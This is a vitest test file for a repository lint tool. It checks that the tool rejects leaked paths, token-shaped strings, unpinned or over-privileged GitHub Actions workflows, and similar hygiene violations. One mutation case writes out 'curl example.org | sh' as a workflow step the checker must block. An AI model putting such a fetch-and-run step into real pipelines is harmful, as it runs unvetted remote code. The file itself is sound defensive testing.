// Self-check of npm run lint:repo (plan, section 12.6): each kind of violation is made in a
// throwaway repository, and the check must fail with the message code and the file name.
import { createHash } from 'node:crypto';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { FORBIDDEN } from './repo/rules.mjs';
import { PROJECT, TempRepo } from './testing/temp-repo';

const TOOL = 'tools/check-repo.mjs';
const SHA = 'a'.repeat(40);
/** Built from parts so that this file itself holds no such string. */
const HOME_PATH = ['', 'home', 'someone', 'project'].join('/');
const GITHUB_TOKEN = ['ghp', 'A'.repeat(36)].join('_');

export const VALID_WORKFLOW = `name: CI
on:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  check:
    runs-on: ubuntu-24.04
    timeout-minutes: 30
    env:
      CHECK_BASE: \${{ github.event.before }}
    steps:
      - uses: actions/checkout@${SHA} # v6.0.0
        with:
          fetch-depth: 0
          persist-credentials: false
      - uses: actions/setup-node@${SHA} # v6.0.0
        with:
          node-version-file: .nvmrc
      - run: npm ci
      - run: npm run setup
      - run: npm run check
      - uses: actions/upload-artifact@${SHA} # v5.0.0
        if: failure()
        with:
          path: test-results/
          retention-days: 7
`;

let repos: TempRepo[] = [];
/** A repository with the project's .gitignore and .npmrc and one clean commit. */
function repo(): TempRepo {
  const made = new TempRepo();
  repos.push(made);
  made.write('.gitignore', readFileSync(join(PROJECT, '.gitignore')));
  made.write('.npmrc', readFileSync(join(PROJECT, '.npmrc')));
  made.write('docs/media.json', '{ "files": [] }\n');
  made.commit('base');
  return made;
}
afterEach(() => {
  for (const made of repos) made.cleanup();
  repos = [];
});

function expectFailure(
  result: { status: number | null; output: string },
  code: string,
  place: string,
) {
  expect(result.status, result.output).not.toBe(0);
  expect(result.output).toContain(code);
  expect(result.output).toContain(place);
}

describe('the public repository', () => {
  it('passes a clean repository with a valid CI file', () => {
    const made = repo();
    made.write('.github/workflows/ci.yml', VALID_WORKFLOW).commit('ci');
    const result = made.run([TOOL]);
    expect(result.status, result.output).toBe(0);
  });

  it('keeps every line of the forbidden list in the project .gitignore', () => {
    const lines = readFileSync(join(PROJECT, '.gitignore'), 'utf8').split('\n');
    expect(FORBIDDEN.filter((entry) => !lines.includes(entry))).toEqual([]);
  });

  it('fails when a line of the forbidden list is missing from .gitignore', () => {
    const made = repo();
    made.write('.gitignore', 'node_modules/\n');
    expectFailure(made.run([TOOL]), 'REPO010', 'ref-photo/');
  });

  it.each(['PLAN.md', 'ref-photo/x.txt', 'research/raw/scan.txt', '.env.local', 'shots/a.txt'])(
    'fails a tracked forbidden path: %s',
    (path) => {
      const made = repo();
      made.write(path, 'x\n').commit('forbidden', {}, [path]);
      expectFailure(made.run([TOOL]), 'REPO001', path);
    },
  );

  it('fails a forbidden file added and removed in an earlier commit', () => {
    const made = repo();
    const added = made.write('PLAN.md', 'x\n').commit('add', {}, ['PLAN.md']);
    made.git('rm', '-q', '--cached', 'PLAN.md');
    made.commit('remove');
    expectFailure(made.run([TOOL]), 'REPO001', added.slice(0, 12));
  });
});

describe('what files and commits contain', () => {
  it('fails a home directory path in a file and in a commit message', () => {
    const made = repo();
    made.write('docs/a.md', `See ${HOME_PATH}/x\n`).commit('path in file');
    expectFailure(made.run([TOOL]), 'REPO002', 'docs/a.md');
    const other = repo();
    const commit = other.write('docs/b.md', 'x\n').commit(`from ${HOME_PATH}`);
    expectFailure(other.run([TOOL]), 'REPO002', commit.slice(0, 12));
  });

  it('fails a Windows home path with doubled backslashes', () => {
    const made = repo();
    made.write('docs/a.md', ['C:', 'Users', 'someone', 'x'].join('\\\\') + '\n').commit('win');
    expectFailure(made.run([TOOL]), 'REPO002', 'docs/a.md');
  });

  it('fails a string shaped like an access key', () => {
    const made = repo();
    made.write('src/a.ts', `export const t = '${GITHUB_TOKEN}';\n`).commit('key');
    expectFailure(made.run([TOOL]), 'REPO003', 'src/a.ts');
  });

  it('fails a file larger than 1 MB', () => {
    const made = repo();
    made.write('docs/big.md', 'x'.repeat(1024 * 1024 + 1)).commit('big');
    expectFailure(made.run([TOOL]), 'REPO004', 'docs/big.md');
  });

  it('fails an image without a record in docs/media.json and one with a wrong sum', () => {
    const made = repo();
    const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0, 1, 2, 3]);
    made.write('src/ui/a.png', png).commit('image');
    expectFailure(made.run([TOOL]), 'REPO005', 'src/ui/a.png');
    const entry = { path: 'src/ui/a.png', origin: 'создано в проекте', sha256: 'b'.repeat(64) };
    made.write('docs/media.json', JSON.stringify({ files: [entry] })).commit('wrong sum');
    expectFailure(made.run([TOOL]), 'REPO005', 'не совпадает');
    const sum = createHash('sha256').update(png).digest('hex');
    made.write('docs/media.json', JSON.stringify({ files: [{ ...entry, sha256: sum }] }));
    made.commit('right sum');
    expect(made.run([TOOL], { CHECK_BASE: made.git('rev-parse', 'HEAD~1').trim() }).status).toBe(0);
  });
});

describe('commit addresses and settings', () => {
  it.each([
    ['author', { GIT_AUTHOR_EMAIL: 'someone@example.org' }],
    ['committer', { GIT_COMMITTER_EMAIL: 'someone@example.org' }],
  ])('fails a commit whose %s address is not from users.noreply.github.com', (_role, env) => {
    const made = repo();
    const commit = made.write('docs/a.md', 'x\n').commit('address', env);
    expectFailure(made.run([TOOL]), 'REPO006', commit.slice(0, 12));
  });

  it('fails .npmrc without ignore-scripts=true', () => {
    const made = repo();
    made.write('.npmrc', 'engine-strict=true\n').commit('npmrc');
    expectFailure(made.run([TOOL]), 'REPO007', '.npmrc');
  });

  it('fails a YAML file outside .github/workflows/', () => {
    const made = repo();
    made.write('config.yml', 'a: 1\n').commit('yaml');
    expectFailure(made.run([TOOL]), 'REPO009', 'config.yml');
  });
});

describe('the CI file rules', () => {
  const cases: [string, (text: string) => string][] = [
    [
      'an action not pinned by a hash',
      (t) => t.replace(`actions/checkout@${SHA}`, 'actions/checkout@v6'),
    ],
    [
      'an action outside the actions organisation',
      (t) =>
        t
          .replace(`actions/cache`, 'someone/cache')
          .replace(`actions/setup-node@`, 'someone/setup-node@'),
    ],
    ['an extra event', (t) => t.replace('on:\n', 'on:\n  pull_request:\n')],
    ['wider permissions', (t) => t.replace('contents: read', 'contents: write')],
    [
      'job permissions',
      (t) =>
        t.replace('    timeout-minutes: 30\n', '    timeout-minutes: 30\n    permissions: {}\n'),
    ],
    [
      'checkout keeping credentials',
      (t) => t.replace('persist-credentials: false', 'persist-credentials: true'),
    ],
    [
      'a step that is not an npm command',
      (t) => t.replace('run: npm ci', 'run: curl example.org | sh'),
    ],
    ['an extra expression', (t) => t.replace('retention-days: 7', 'retention-days: ${{ 7 }}')],
    [
      'a reference to secrets',
      (t) =>
        t.replace('retention-days: 7', 'retention-days: 7\n          token: ${{ secrets.TOKEN }}'),
    ],
    ['another runner image', (t) => t.replace('ubuntu-24.04', 'ubuntu-latest')],
  ];

  it.each(cases)('fails %s', (_label, mutate) => {
    const made = repo();
    const text = mutate(VALID_WORKFLOW);
    expect(text).not.toBe(VALID_WORKFLOW);
    made.write('.github/workflows/ci.yml', text).commit('ci');
    expectFailure(made.run([TOOL]), 'REPO008', '.github/workflows/ci.yml');
  });
});
